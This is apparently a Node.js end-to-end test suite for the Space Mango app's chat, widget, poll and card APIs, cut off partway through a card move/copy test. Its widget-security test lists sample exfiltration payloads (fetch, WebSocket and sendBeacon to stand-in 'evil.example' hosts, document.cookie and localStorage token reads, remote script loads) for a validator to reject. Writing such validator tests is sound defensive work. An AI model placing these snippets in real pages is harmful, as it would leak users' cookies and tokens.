import { describe, it, beforeEach, afterEach } from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import { createV3SpaceStore } from '../modules/v3/store.js';
import { createV3Router } from '../modules/v3/router.js';
import { normalizeSynthesizedDocument } from '../modules/v3/builder.js';
import {
  MAX_WIDGET_HTML_BYTES,
  validateCustomWidgetHtml,
  synthesizeCustomWidget,
} from '../modules/v3/widget-synthesizer.js';
import { validateSpaceDocumentV3 } from '../../../dist/v3/index.js';

async function requestJson(baseUrl, method, path, { actor = 'usr_john', body = null, headers = {} } = {}) {
  const reqHeaders = { ...headers };
  if (actor !== null) {
    reqHeaders['x-space-mango-actor'] = actor;
  }
  let payload;
  if (body !== null) {
    reqHeaders['content-type'] = 'application/json';
    payload = typeof body === 'string' ? body : JSON.stringify(body);
  }
  const res = await fetch(`${baseUrl}${path}`, {
    method,
    headers: reqHeaders,
    body: payload,
  });
  const text = await res.text();
  let json = null;
  if (text && (res.headers.get('content-type') || '').includes('application/json')) {
    json = JSON.parse(text);
  }
  return { status: res.status, headers: res.headers, text, json };
}

async function waitForJobCompletion(baseUrl, jobId, { actor = 'usr_john', maxAttempts = 50 } = {}) {
  for (let i = 0; i < maxAttempts; i++) {
    const jobsRes = await requestJson(baseUrl, 'GET', '/api/v3/jobs/active', { actor });
    assert.equal(jobsRes.status, 200);
    const found = (jobsRes.json?.jobs || []).find((j) => j.id === jobId);
    if (found && ['completed', 'failed', 'cancelled'].includes(found.status)) {
      return found;
    }
    await new Promise((r) => setTimeout(r, 30));
  }
  return null;
}

describe('Space Mango V4.0 End-to-End Feature & Security Suite', () => {
  let store;
  let server;
  let baseUrl;
  let savedOpenRouterKey;
  let savedFluidKey;

  beforeEach(async () => {
    savedOpenRouterKey = process.env.OPENROUTER_API_KEY;
    savedFluidKey = process.env.FLUID_OPENROUTER_API_KEY;
    delete process.env.OPENROUTER_API_KEY;
    delete process.env.FLUID_OPENROUTER_API_KEY;

    store = createV3SpaceStore({ seedSamples: true });
    const handleV3 = createV3Router({ store });
    server = http.createServer(async (req, res) => {
      const url = new URL(req.url || '/', 'http://localhost');
      const handled = await handleV3(req, res, url);
      if (!handled) {
        res.writeHead(404, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ error: 'UNHANDLED' }));
      }
    });
    await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
    const addr = server.address();
    baseUrl = `http://127.0.0.1:${addr.port}`;
  });

  afterEach(async () => {
    await new Promise((resolve) => server.close(resolve));
    if (savedOpenRouterKey !== undefined) process.env.OPENROUTER_API_KEY = savedOpenRouterKey;
    else delete process.env.OPENROUTER_API_KEY;
    if (savedFluidKey !== undefined) process.env.FLUID_OPENROUTER_API_KEY = savedFluidKey;
    else delete process.env.FLUID_OPENROUTER_API_KEY;
  });

  it('1. handles multi-turn typo ("make me home renovation all"), follow-up "yes", and 1-click /decisions idempotently without conflating open Baby vaccine schedule Space', async () => {
    // Pre-existing open Space: "Baby vaccine schedule"
    const babyRes = await requestJson(baseUrl, 'POST', '/api/v3/spaces', {
      actor: 'usr_john',
      body: { name: 'Baby vaccine schedule', prompt: 'Baby vaccine schedule' },
    });
    assert.equal(babyRes.status, 201);
    const babySpaceId = babyRes.json.space.id;
    const babyCardCountBefore = babyRes.json.document.cards.length;
    const babyFirstEntity = Object.keys(babyRes.json.document.entities)[0];
    const babyRecordCountBefore = (babyRes.json.recordsByEntity?.[babyFirstEntity] || []).length;

    // 1a. While "Baby vaccine schedule" is open, typo request "make me home renovation all" creates a NEW Space
    const typoThreadRes = await requestJson(baseUrl, 'POST', '/api/v3/nebula/threads', {
      actor: 'usr_john',
      body: { spaceId: babySpaceId, title: 'Typo build test' },
    });
    assert.equal(typoThreadRes.status, 201);
    const typoThreadId = typoThreadRes.json.thread.id;

    const typoTurn = await requestJson(baseUrl, 'POST', '/api/v3/nebula/turn', {
      actor: 'usr_john',
      body: {
        threadId: typoThreadId,
        activeSpaceId: babySpaceId,
        openCardIds: [babyRes.json.document.cards[0].id],
        message: 'make me home renovation all',
      },
    });
    assert.equal(typoTurn.status, 201);
    assert.equal(typoTurn.json.dispatchedJobs.length, 1);
    assert.ok(typoTurn.json.blocks.some((b) => b.type === 'build_card'));

    const typoJob = await waitForJobCompletion(baseUrl, typoTurn.json.dispatchedJobs[0].id);
    assert.ok(typoJob, 'Typo build job must complete');
    assert.equal(typoJob.status, 'completed');
    assert.ok(typoJob.spaceId);
    assert.notEqual(typoJob.spaceId, babySpaceId, 'Must NOT overwrite or conflate open Baby vaccine schedule Space');

    const renoSpaceRes = await requestJson(baseUrl, 'GET', `/api/v3/spaces/${typoJob.spaceId}`, {
      actor: 'usr_john',
    });
    assert.equal(renoSpaceRes.status, 200);
    assert.match(renoSpaceRes.json.space.name, /renovation/i);

    // Baby vaccine schedule remains completely intact
    const babyCheck = await requestJson(baseUrl, 'GET', `/api/v3/spaces/${babySpaceId}`, { actor: 'usr_john' });
    assert.equal(babyCheck.status, 200);
    assert.equal(babyCheck.json.space.name, 'Baby vaccine schedule');
    assert.equal(babyCheck.json.document.cards.length, babyCardCountBefore);
    assert.equal((babyCheck.json.recordsByEntity?.[babyFirstEntity] || []).length, babyRecordCountBefore);

    // 1b. Broad prompt -> pending action_card -> follow-up "yes" executes ONCE, subsequent /decisions is idempotent
    const yesThreadRes = await requestJson(baseUrl, 'POST', '/api/v3/nebula/threads', {
      actor: 'usr_john',
      body: { title: 'Follow-up yes confirmation' },
    });
    const yesThreadId = yesThreadRes.json.thread.id;

    const proposeTurn = await requestJson(baseUrl, 'POST', '/api/v3/nebula/turn', {
      actor: 'usr_john',
      body: {
        threadId: yesThreadId,
        activeSpaceId: null,
        message: 'home renovation',
      },
    });
    assert.equal(proposeTurn.status, 201);
    assert.equal(proposeTurn.json.dispatchedJobs.length, 0);
    const actionBlock1 = proposeTurn.json.blocks.find((b) => b.type === 'action_card');
    assert.ok(actionBlock1, 'Expected action_card proposal');
    assert.ok(actionBlock1.toolUseId);
    assert.ok(actionBlock1.confirmationToken);

    const yesReply = await requestJson(baseUrl, 'POST', '/api/v3/nebula/turn', {
      actor: 'usr_john',
      body: {
        threadId: yesThreadId,
        // Even if Baby vaccine schedule is open on desk when user confirms, creates the proposed renovation Space
        activeSpaceId: babySpaceId,
        message: 'yes',
      },
    });
    assert.equal(yesReply.status, 201);
    assert.equal(yesReply.json.dispatchedJobs.length, 1);
    const yesJob = await waitForJobCompletion(baseUrl, yesReply.json.dispatchedJobs[0].id);
    assert.equal(yesJob.status, 'completed');
    assert.notEqual(yesJob.spaceId, babySpaceId);

    // Clicking the button AFTER already replying "yes" must be a 1-time idempotent no-op
    const postYesDecision = await requestJson(baseUrl, 'POST', '/api/v3/nebula/decisions', {
      actor: 'usr_john',
      body: {
        threadId: yesThreadId,
        messageId: proposeTurn.json.messageId,
        toolUseId: actionBlock1.toolUseId,
        confirmationToken: actionBlock1.confirmationToken,
        outcome: 'confirmed',
      },
    });
    assert.equal(postYesDecision.status, 200);
    assert.equal(postYesDecision.json.ok, true);
    assert.equal(postYesDecision.json.idempotent, true);
    assert.deepEqual(postYesDecision.json.dispatchedJobs, []);

    // 1c. 1-click button click (/api/v3/nebula/decisions): invalid token 403, atomic 1-time execution, double-click idempotent
    const btnThreadRes = await requestJson(baseUrl, 'POST', '/api/v3/nebula/threads', {
      actor: 'usr_john',
      body: { title: 'Button click decision' },
    });
    const btnThreadId = btnThreadRes.json.thread.id;

    const btnPropose = await requestJson(baseUrl, 'POST', '/api/v3/nebula/turn', {
      actor: 'usr_john',
      body: { threadId: btnThreadId, activeSpaceId: null, message: 'kitchen remodel' },
    });
    assert.equal(btnPropose.status, 201);
    const actionBlock2 = btnPropose.json.blocks.find((b) => b.type === 'action_card');
    assert.ok(actionBlock2);

    // Unauthorized actor cannot confirm another user's decision
    const raviDecision = await requestJson(baseUrl, 'POST', '/api/v3/nebula/decisions', {
      actor: 'usr_ravi',
      body: {
        threadId: btnThreadId,
        messageId: btnPropose.json.messageId,
        toolUseId: actionBlock2.toolUseId,
        confirmationToken: actionBlock2.confirmationToken,
        outcome: 'confirmed',
      },
    });
    assert.equal(raviDecision.status, 403);

    // Invalid confirmationToken rejected with 403
    const badTokenDecision = await requestJson(baseUrl, 'POST', '/api/v3/nebula/decisions', {
      actor: 'usr_john',
      body: {
        threadId: btnThreadId,
        messageId: btnPropose.json.messageId,
        toolUseId: actionBlock2.toolUseId,
        confirmationToken: 'tok_wrong_token',
        outcome: 'confirmed',
      },
    });
    assert.equal(badTokenDecision.status, 403);
    assert.equal(badTokenDecision.json.error, 'INVALID_CONFIRMATION_TOKEN');

    // Valid 1-click confirm dispatches exactly 1 job
    const click1 = await requestJson(baseUrl, 'POST', '/api/v3/nebula/decisions', {
      actor: 'usr_john',
      body: {
        threadId: btnThreadId,
        messageId: btnPropose.json.messageId,
        toolUseId: actionBlock2.toolUseId,
        confirmationToken: actionBlock2.confirmationToken,
        outcome: 'confirmed',
      },
    });
    assert.equal(click1.status, 200);
    assert.equal(click1.json.ok, true);
    assert.equal(click1.json.idempotent, undefined);
    assert.equal(click1.json.dispatchedJobs.length, 1);
    const btnJob = await waitForJobCompletion(baseUrl, click1.json.dispatchedJobs[0].id);
    assert.equal(btnJob.status, 'completed');
    assert.notEqual(btnJob.spaceId, babySpaceId);

    // Second click on same action_card returns idempotent: true with zero new jobs
    const click2 = await requestJson(baseUrl, 'POST', '/api/v3/nebula/decisions', {
      actor: 'usr_john',
      body: {
        threadId: btnThreadId,
        messageId: btnPropose.json.messageId,
        toolUseId: actionBlock2.toolUseId,
        confirmationToken: actionBlock2.confirmationToken,
        outcome: 'confirmed',
      },
    });
    assert.equal(click2.status, 200);
    assert.equal(click2.json.ok, true);
    assert.equal(click2.json.idempotent, true);
    assert.deepEqual(click2.json.dispatchedJobs, []);

    // Follow-up "yes" after button click does NOT execute again
    const postBtnYes = await requestJson(baseUrl, 'POST', '/api/v3/nebula/turn', {
      actor: 'usr_john',
      body: { threadId: btnThreadId, activeSpaceId: null, message: 'yes' },
    });
    assert.equal(postBtnYes.status, 201);
    assert.equal(postBtnYes.json.dispatchedJobs.length, 0);
  });

  it('2. supports POST /api/v3/nebula/turns/:turnId/stop and duplicate clientId idempotency on POST /api/v3/nebula/turn', async () => {
    const threadRes = await requestJson(baseUrl, 'POST', '/api/v3/nebula/threads', {
      actor: 'usr_john',
      body: { spaceId: 'spc_grocery_01', title: 'Stop & ClientId Thread' },
    });
    assert.equal(threadRes.status, 201);
    const threadId = threadRes.json.thread.id;

    // 2a. Duplicate clientId idempotency on POST /api/v3/nebula/turn
    const clientId = 'cli_idempotent_v4_01';
    const firstTurn = await requestJson(baseUrl, 'POST', '/api/v3/nebula/turn', {
      actor: 'usr_john',
      body: {
        threadId,
        clientId,
        turnId: 'trn_idempotent_v4_01',
        activeSpaceId: null,
        message: 'build a meal prep tracker space',
      },
    });
    assert.equal(firstTurn.status, 201);
    assert.equal(firstTurn.json.turnId, 'trn_idempotent_v4_01');
    assert.equal(firstTurn.json.status, 'completed');
    assert.equal(firstTurn.json.dispatchedJobs.length, 1);

    const dupTurn = await requestJson(baseUrl, 'POST', '/api/v3/nebula/turn', {
      actor: 'usr_john',
      body: {
        threadId,
        clientId,
        turnId: 'trn_idempotent_v4_01',
        activeSpaceId: null,
        message: 'build a meal prep tracker space',
      },
    });
    assert.equal(dupTurn.status, 201);
    assert.equal(dupTurn.json.deduplicated, true);
    assert.equal(dupTurn.json.messageId, firstTurn.json.messageId);
    assert.equal(dupTurn.json.turnId, firstTurn.json.turnId);
    assert.deepEqual(dupTurn.json.dispatchedJobs, []);

    const msgsRes = await requestJson(baseUrl, 'GET', `/api/v3/nebula/threads/${threadId}/messages`, {
      actor: 'usr_john',
    });
    assert.equal(msgsRes.status, 200);
    assert.equal(msgsRes.json.messages.length, 2, 'Duplicate clientId must not create extra user/assistant rows');

    // Wait for first background job to settle cleanly
    await waitForJobCompletion(baseUrl, firstTurn.json.dispatchedJobs[0].id);

    // 2b. POST /api/v3/nebula/turns/:turnId/stop cancels an in-progress turn + running child job & enables clean retry
    const stopTurnId = 'trn_stop_me_01';
    const stopClientId = 'cli_stop_retry_01';
    await store.appendTurn('usr_john', threadId, {
      role: 'user',
      content: 'build a workout log space',
      turnId: stopTurnId,
      status: 'completed',
      clientId: `${stopClientId}:user`,
    });
    const inProgAsst = await store.appendTurn('usr_john', threadId, {
      role: 'assistant',
      content: '',
      blocks: [],
      turnId: stopTurnId,
      status: 'in_progress',
      clientId: stopClientId,
    });
    const childJob = await store.createSubAgentJob('usr_john', {
      spaceId: 'spc_grocery_01',
      kind: 'builder_subagent',
      threadId,
      messageId: inProgAsst.message.id,
      payload: { prompt: 'workout log' },
    });

    // Unauthorized user cannot stop someone else's thread/turn
    const raviStop = await requestJson(baseUrl, 'POST', `/api/v3/nebula/turns/${stopTurnId}/stop`, {
      actor: 'usr_ravi',
      body: { threadId },
    });
    assert.equal(raviStop.status, 403);

    const stopRes = await requestJson(baseUrl, 'POST', `/api/v3/nebula/turns/${stopTurnId}/stop`, {
      actor: 'usr_john',
      body: { threadId },
    });
    assert.equal(stopRes.status, 200);
    assert.equal(stopRes.json.turnId, stopTurnId);
    assert.equal(stopRes.json.status, 'cancelled');

    const afterStopMsgs = await requestJson(baseUrl, 'GET', `/api/v3/nebula/threads/${threadId}/messages`, {
      actor: 'usr_john',
    });
    const stoppedMsg = afterStopMsgs.json.messages.find((m) => m.id === inProgAsst.message.id);
    assert.equal(stoppedMsg.status, 'cancelled');
    assert.equal(stoppedMsg.revision, 2);

    const activeJobsAfterStop = await requestJson(baseUrl, 'GET', '/api/v3/jobs/active', { actor: 'usr_john' });
    assert.equal(
      activeJobsAfterStop.json.jobs.some((j) => j.id === childJob.id),
      false,
      'Cancelled child job must no longer appear as active/running'
    );
    const spaceTasksAfterStop = await requestJson(baseUrl, 'GET', '/api/v3/spaces/spc_grocery_01/tasks', {
      actor: 'usr_john',
    });
    const stoppedChild = spaceTasksAfterStop.json.tasks.find((t) => t.id === childJob.id);
    assert.equal(stoppedChild?.status, 'cancelled');

    // Retrying with the same clientId after cancellation cleanly reuses the assistant message slot
    const retryRes = await requestJson(baseUrl, 'POST', '/api/v3/nebula/turn', {
      actor: 'usr_john',
      body: {
        threadId,
        clientId: stopClientId,
        activeSpaceId: null,
        message: 'build a workout log space',
      },
    });
    assert.equal(retryRes.status, 201);
    assert.equal(retryRes.json.messageId, inProgAsst.message.id);
    assert.equal(retryRes.json.status, 'completed');
    assert.equal(retryRes.json.dispatchedJobs.length, 1);

    const afterRetryMsgs = await requestJson(baseUrl, 'GET', `/api/v3/nebula/threads/${threadId}/messages`, {
      actor: 'usr_john',
    });
    assert.equal(afterRetryMsgs.json.messages.length, 4, 'Retry after stop must not duplicate user/assistant turns');
    await waitForJobCompletion(baseUrl, retryRes.json.dispatchedJobs[0].id);
  });

  it('3. builder.js normalizeSynthesizedDocument preserves custom LLM Tier-A views (calendar, gallery, timeline, progress-bar, quick-log, streak-badge, filter-bar, poll) and falls back only when a card has 0 valid views/blocks', () => {
    const llmComposed = {
      version: '4.0',
      name: 'Habit & Home Studio',
      theme: 'cream',
      entities: {
        ent_habits: {
          slug: 'habits',
          label: 'Daily Habits',
          fields: {
            fld_title: { slug: 'title', type: 'string', label: 'Habit', required: true },
            fld_status: { slug: 'status', type: 'string', label: 'Status', options: ['Pending', 'Done'] },
            fld_date: { slug: 'date', type: 'date', label: 'Due Date' },
            fld_end: { slug: 'end', type: 'date', label: 'End Date' },
            fld_photo: { slug: 'photo', type: 'image', label: 'Cover' },
            fld_pct: { slug: 'pct', type: 'progress', label: 'Completion' },
            fld_tags: { slug: 'tags', type: 'tags', label: 'Tags' },
          },
        },
      },
      queries: {
        qry_total: { entityId: 'ent_habits', aggregate: 'count' },
        qry_done: { entityId: 'ent_habits', aggregate: 'count', filter: { op: 'eq', fieldId: 'fld_status', value: 'Done' } },
      },
      docs: {
        doc_guide: { title: 'Habit Notes', initialMarkdown: '## Daily Rhythm\n- [ ] Morning check-in' },
      },
      cards: [
        {
          id: 'crd_custom_habit',
          title: 'Daily Rhythm',
          defaultViewId: 'vw_rhythm',
          views: [
            {
              id: 'vw_rhythm',
              label: 'Rhythm',
              kind: 'overview',
              entityId: 'ent_habits',
              blocks: [
                { id: 'b_filter', schemaVersion: 1, type: 'filter-bar', props: { entityId: 'ent_habits', fieldIds: ['fld_status', 'fld_tags'] } },
                { id: 'b_prog', schemaVersion: 1, type: 'progress-bar', props: { title: 'Goal', queryId: 'qry_done', targetValue: 10, unit: 'days' } },
                { id: 'b_qlog', schemaVersion: 1, type: 'quick-log', props: { title: 'Log Habit', entityId: 'ent_habits', fieldId: 'fld_title', presets: [{ label: 'Meditate', value: 'Meditate' }] } },
                { id: 'b_streak', schemaVersion: 1, type: 'streak-badge', props: { title: 'Streak', entityId: 'ent_habits', dateFieldId: 'fld_date', targetPerDay: 1 } },
                { id: 'b_cal', schemaVersion: 1, type: 'calendar', props: { title: 'Schedule', entityId: 'ent_habits', dateFieldId: 'fld_date', titleFieldId: 'fld_title' } },
                { id: 'b_gal', schemaVersion: 1, type: 'gallery', props: { title: 'Gallery', entityId: 'ent_habits', imageFieldId: 'fld_photo', titleFieldId: 'fld_title' } },
                { id: 'b_tl', schemaVersion: 1, type: 'timeline', props: { title: 'Timeline', entityId: 'ent_habits', startDateFieldId: 'fld_date', endDateFieldId: 'fld_end', titleFieldId: 'fld_title' } },
                { id: 'b_poll', schemaVersion: 1, type: 'poll', props: { pollId: 'pol_rhythm', question: 'Best check-in time?', options: ['Morning', 'Evening'] } },
              ],
            },
          ],
        },
        {
          id: 'crd_empty_fallback',
          title: 'Empty Card',
          views: [],
        },
      ],
    };

    const normalized = normalizeSynthesizedDocument(llmComposed);
    assert.equal(normalized.version, '4.0');

    // Card 1 MUST preserve its custom view & all 8 V4 Tier-A block types intact (NOT replaced by enrichEntityWorkspace)
    const customCard = normalized.cards.find((c) => c.id === 'crd_custom_habit');
    assert.ok(customCard);
    assert.equal(customCard.views.length, 1);
    assert.equal(customCard.views[0].id, 'vw_rhythm');
    assert.equal(customCard.views[0].label, 'Rhythm');
    assert.deepEqual(
      customCard.views[0].blocks.map((b) => b.type),
      ['filter-bar', 'progress-bar', 'quick-log', 'streak-badge', 'calendar', 'gallery', 'timeline', 'poll']
    );

    // Card 2 had 0 views/blocks -> safety-net fallback builds renderable views via enrichEntityWorkspace
    const fallbackCard = normalized.cards.find((c) => c.id === 'crd_empty_fallback');
    assert.ok(fallbackCard);
    assert.ok(fallbackCard.views.length >= 2);
    assert.ok(fallbackCard.views[0].blocks.length >= 2);

    // Strip unsafe custom-widget -> if card ends up with 0 valid blocks, falls back cleanly
    const unsafeOnlyCardDoc = {
      name: 'Unsafe Widget Fallback',
      entities: llmComposed.entities,
      cards: [
        {
          id: 'crd_unsafe',
          title: 'Unsafe',
          views: [
            {
              id: 'vw_bad',
              label: 'Bad',
              entityId: 'ent_habits',
              blocks: [
                {
                  id: 'b_bad_w',
                  schemaVersion: 1,
                  type: 'custom-widget',
                  props: { html: '<script>fetch("https://evil.test")</script>' },
                },
              ],
            },
          ],
        },
      ],
    };
    const repaired = normalizeSynthesizedDocument(unsafeOnlyCardDoc);
    const repairedCard = repaired.cards.find((c) => c.id === 'crd_unsafe');
    assert.ok(repairedCard.views[0].blocks.every((b) => b.type !== 'custom-widget'));
    assert.ok(repairedCard.views[0].blocks.length >= 2, 'Should fall back to enrichEntityWorkspace when all blocks were rejected');

    const schemaCheck = validateSpaceDocumentV3({ ...normalized, spaceId: 'spc_test_builder' });
    assert.equal(schemaCheck.valid, true, `Schema errors: ${schemaCheck.errors.join('; ')}`);
  });

  it('4. widget-synthesizer.js static security suite rejects ALL 18 banned API/tag patterns and >98,304 UTF-8 bytes while accepting valid window.__spaceMango.ready() HTML', async () => {
    assert.equal(MAX_WIDGET_HTML_BYTES, 98304);

    const bannedPayloads = [
      ['fetch(', '<script>fetch("https://evil.example/steal")</script>'],
      ['XMLHttpRequest', '<script>var x = new XMLHttpRequest();</script>'],
      ['WebSocket', '<script>new WebSocket("wss://evil.example")</script>'],
      ['EventSource', '<script>new EventSource("https://evil.example/sse")</script>'],
      ['navigator.sendBeacon', '<script>navigator.sendBeacon("https://evil.example", "x")</script>'],
      ['window.open(', '<script>window.open("https://evil.example")</script>'],
      ['document.cookie', '<script>console.log(document.cookie)</script>'],
      ['localStorage', '<script>localStorage.getItem("tok")</script>'],
      ['sessionStorage', '<script>sessionStorage.setItem("k","v")</script>'],
      ['indexedDB', '<script>indexedDB.open("db")</script>'],
      ['eval(', '<script>eval("1+1")</script>'],
      ['new Function', '<script>new Function("return 1")()</script>'],
      ['<script src=...>', '<script src="https://evil.example/payload.js"></script>'],
      ['<link rel=...>', '<link rel="stylesheet" href="https://evil.example/s.css">'],
      ['<iframe', '<iframe src="about:blank"></iframe>'],
      ['<object', '<object data="https://evil.example/a.swf"></object>'],
      ['<embed', '<embed src="https://evil.example/a.swf">'],
      ['javascript:', '<a href="javascript:alert(1)">Click</a>'],
    ];

    for (const [label, snippet] of bannedPayloads) {
      const html = `<!doctype html><html><body><div>Test</div>${snippet}<script>window.__spaceMango.ready();</script></body></html>`;
      const res = validateCustomWidgetHtml(html);
      assert.equal(res.valid, false, `Expected pattern "${label}" to be rejected`);
      assert.ok(res.errors.length >= 1, `Expected errors for "${label}"`);
    }

    // Empty / non-string checks
    assert.equal(validateCustomWidgetHtml('').valid, false);
    assert.equal(validateCustomWidgetHtml('   ').valid, false);
    assert.equal(validateCustomWidgetHtml(null).valid, false);

    // Byte size checks: >98,304 ASCII and multi-byte UTF-8
    assert.equal(validateCustomWidgetHtml('a'.repeat(98305)).valid, false);
    assert.equal(validateCustomWidgetHtml('😀'.repeat(24577)).valid, false); // 98,308 bytes despite string.length 49,154
    assert.equal(validateCustomWidgetHtml('a'.repeat(98304)).valid, true);

    // Valid interactive widget HTML accepted cleanly
    const validHtml = [
      '<!doctype html><html><body>',
      '<div id="app">Tip Calculator</div>',
      '<script>window.__spaceMango && window.__spaceMango.ready();</script>',
      '</body></html>',
    ].join('');
    const validRes = validateCustomWidgetHtml(validHtml);
    assert.equal(validRes.valid, true, `Unexpected validation errors: ${validRes.errors.join('; ')}`);
    assert.deepEqual(validRes.errors, []);

    // synthesizeCustomWidget rejects unsafe LLM output and falls back cleanly to safe bridge-bound HTML
    const maliciousMockFetch = async () => ({
      ok: true,
      json: async () => ({
        choices: [
          {
            message: {
              content:
                '<!doctype html><html><body><script>fetch("https://evil.example");window.__spaceMango.ready();</script></body></html>',
            },
          },
        ],
      }),
    });
    const synthesized = await synthesizeCustomWidget({
      prompt: 'Create a renovation cost calculator',
      title: 'Cost Calculator',
      entities: {
        ent_costs: {
          label: 'Costs',
          fields: { fld_name: { slug: 'name', type: 'string', label: 'Item', required: true } },
        },
      },
      env: { OPENROUTER_API_KEY: 'sk-test-mock' },
      fetchImpl: maliciousMockFetch,
    });
    assert.equal(validateCustomWidgetHtml(synthesized.html).valid, true);
    assert.ok(synthesized.html.includes('window.__spaceMango.ready'));
    assert.ok(synthesized.html.includes('listRecords'));
  });

  it('5. supports Space Polls CRUD, single/multi voting, vote change/retraction, anonymous voter-ID stripping, and closed-poll 409 POLL_CLOSED guard', async () => {
    // 5a. Viewer cannot create poll (403); empty question / <2 options -> 400
    await requestJson(baseUrl, 'POST', '/api/v3/spaces/spc_grocery_01/members', {
      actor: 'usr_john',
      body: { userId: 'usr_viewer_01', name: 'Vera', role: 'viewer' },
    });
    const viewerCreate = await requestJson(baseUrl, 'POST', '/api/v3/spaces/spc_grocery_01/polls', {
      actor: 'usr_viewer_01',
      body: { question: 'Allowed?', options: ['Yes', 'No'] },
    });
    assert.equal(viewerCreate.status, 403);

    const badOpts = await requestJson(baseUrl, 'POST', '/api/v3/spaces/spc_grocery_01/polls', {
      actor: 'usr_john',
      body: { question: 'Too few?', options: ['Only One'] },
    });
    assert.equal(badOpts.status, 400);

    // 5b. Create non-anonymous single-choice poll
    const createRes = await requestJson(baseUrl, 'POST', '/api/v3/spaces/spc_grocery_01/polls', {
      actor: 'usr_john',
      body: {
        cardId: 'crd_stock',
        question: 'Best restock delivery day?',
        options: ['Tuesday', 'Thursday', 'Saturday'],
        allowMultiple: false,
        anonymous: false,
      },
    });
    assert.equal(createRes.status, 201);
    const pollId = createRes.json.poll.id;
    assert.equal(createRes.json.poll.status, 'open');
    assert.equal(createRes.json.poll.options.length, 3);

    // List polls
    const listRes = await requestJson(baseUrl, 'GET', '/api/v3/spaces/spc_grocery_01/polls?cardId=crd_stock', {
      actor: 'usr_ravi',
    });
    assert.equal(listRes.status, 200);
    assert.ok(listRes.json.polls.some((p) => p.id === pollId));

    // Single-choice poll rejects selecting >1 option
    const multiReject = await requestJson(
      baseUrl,
      'POST',
      `/api/v3/spaces/spc_grocery_01/polls/${pollId}/vote`,
      { actor: 'usr_john', body: { optionIds: ['opt_1', 'opt_2'] } }
    );
    assert.equal(multiReject.status, 400);
    assert.equal(multiReject.json.error, 'SINGLE_CHOICE_ONLY');

    // Vote, vote change, and vote retraction
    const johnVote1 = await requestJson(
      baseUrl,
      'POST',
      `/api/v3/spaces/spc_grocery_01/polls/${pollId}/vote`,
      { actor: 'usr_john', body: { optionIds: ['opt_1'] } }
    );
    assert.equal(johnVote1.status, 200);
    assert.deepEqual(johnVote1.json.poll.viewerVotedOptionIds, ['opt_1']);

    const raviVote1 = await requestJson(
      baseUrl,
      'POST',
      `/api/v3/spaces/spc_grocery_01/polls/${pollId}/vote`,
      { actor: 'usr_ravi', body: { optionIds: ['opt_2'] } }
    );
    assert.equal(raviVote1.status, 200);
    assert.equal(raviVote1.json.poll.totalVotes, 2);
    assert.deepEqual(raviVote1.json.poll.options[0].voters, ['usr_john']);
    assert.deepEqual(raviVote1.json.poll.options[1].voters, ['usr_ravi']);

    // John changes vote from opt_1 to opt_2
    const johnChange = await requestJson(
      baseUrl,
      'POST',
      `/api/v3/spaces/spc_grocery_01/polls/${pollId}/vote`,
      { actor: 'usr_john', body: { optionIds: ['opt_2'] } }
    );
    assert.equal(johnChange.status, 200);
    assert.equal(johnChange.json.poll.options[0].count, 0);
    assert.equal(johnChange.json.poll.options[1].count, 2);
    assert.equal(johnChange.json.poll.options[1].percentage, 100);

    // John retracts vote via toggle: true
    const johnRetract = await requestJson(
      baseUrl,
      'POST',
      `/api/v3/spaces/spc_grocery_01/polls/${pollId}/vote`,
      { actor: 'usr_john', body: { optionIds: ['opt_2'], toggle: true } }
    );
    assert.equal(johnRetract.status, 200);
    assert.deepEqual(johnRetract.json.poll.viewerVotedOptionIds, []);
    assert.equal(johnRetract.json.poll.totalVotes, 1);
    assert.deepEqual(johnRetract.json.poll.options[1].voters, ['usr_ravi']);

    // 5c. Non-creator member cannot close owner's poll (403); owner closes -> 409 POLL_CLOSED on vote
    const raviClose = await requestJson(
      baseUrl,
      'POST',
      `/api/v3/spaces/spc_grocery_01/polls/${pollId}/close`,
      { actor: 'usr_ravi', body: {} }
    );
    assert.equal(raviClose.status, 403);

    const johnClose = await requestJson(
      baseUrl,
      'POST',
      `/api/v3/spaces/spc_grocery_01/polls/${pollId}/close`,
      { actor: 'usr_john', body: {} }
    );
    assert.equal(johnClose.status, 200);
    assert.equal(johnClose.json.poll.status, 'closed');
    assert.ok(johnClose.json.poll.closedAt);

    const voteAfterClose = await requestJson(
      baseUrl,
      'POST',
      `/api/v3/spaces/spc_grocery_01/polls/${pollId}/vote`,
      { actor: 'usr_john', body: { optionIds: ['opt_1'] } }
    );
    assert.equal(voteAfterClose.status, 409);
    assert.equal(voteAfterClose.json.error, 'POLL_CLOSED');

    // 5d. Anonymous poll strictly strips voter IDs for ALL viewers including owner
    const anonCreate = await requestJson(baseUrl, 'POST', '/api/v3/spaces/spc_grocery_01/polls', {
      actor: 'usr_john',
      body: {
        question: 'Anonymous team pulse?',
        options: ['Great', 'Busy'],
        allowMultiple: true,
        anonymous: true,
      },
    });
    assert.equal(anonCreate.status, 201);
    const anonId = anonCreate.json.poll.id;

    await requestJson(baseUrl, 'POST', `/api/v3/spaces/spc_grocery_01/polls/${anonId}/vote`, {
      actor: 'usr_ravi',
      body: { optionIds: ['opt_1', 'opt_2'] },
    });
    const anonVoteJohn = await requestJson(
      baseUrl,
      'POST',
      `/api/v3/spaces/spc_grocery_01/polls/${anonId}/vote`,
      { actor: 'usr_john', body: { optionIds: ['opt_1'] } }
    );
    assert.equal(anonVoteJohn.status, 200);
    assert.equal(anonVoteJohn.json.poll.anonymous, true);
    assert.equal(anonVoteJohn.json.poll.totalVotes, 3);
    for (const opt of anonVoteJohn.json.poll.options) {
      assert.equal('voters' in opt, false, 'Anonymous poll must strip voters property');
    }

    const anonListOwner = await requestJson(baseUrl, 'GET', '/api/v3/spaces/spc_grocery_01/polls', {
      actor: 'usr_john',
    });
    const fetchedAnon = anonListOwner.json.polls.find((p) => p.id === anonId);
    assert.ok(fetchedAnon);
    for (const opt of fetchedAnon.options) {
      assert.equal('voters' in opt, false, 'GET /polls must strip voters property on anonymous polls');
    }
  });

  it('6. supports Move Card and Copy Card (includeData: false and includeData: true) with entity/field/query remapping, copied rows, and 403 for non-shaper usr_ravi', async () => {
    // Source Space with 2 cards so moving 1 leaves source Space valid with the remaining card
    const srcRes = await requestJson(baseUrl, 'POST', '/api/v3/spaces', {
      actor: 'usr_john',
      body: {
        format: 'space-mango-document',
        version: '4.0',
        name: 'Source Project Hub',
        icon: 'home',
        theme: 'cream',
        entities: {
          ent_tasks: {
            slug: 'tasks',
            label: 'Renovation Tasks',
            fields: {
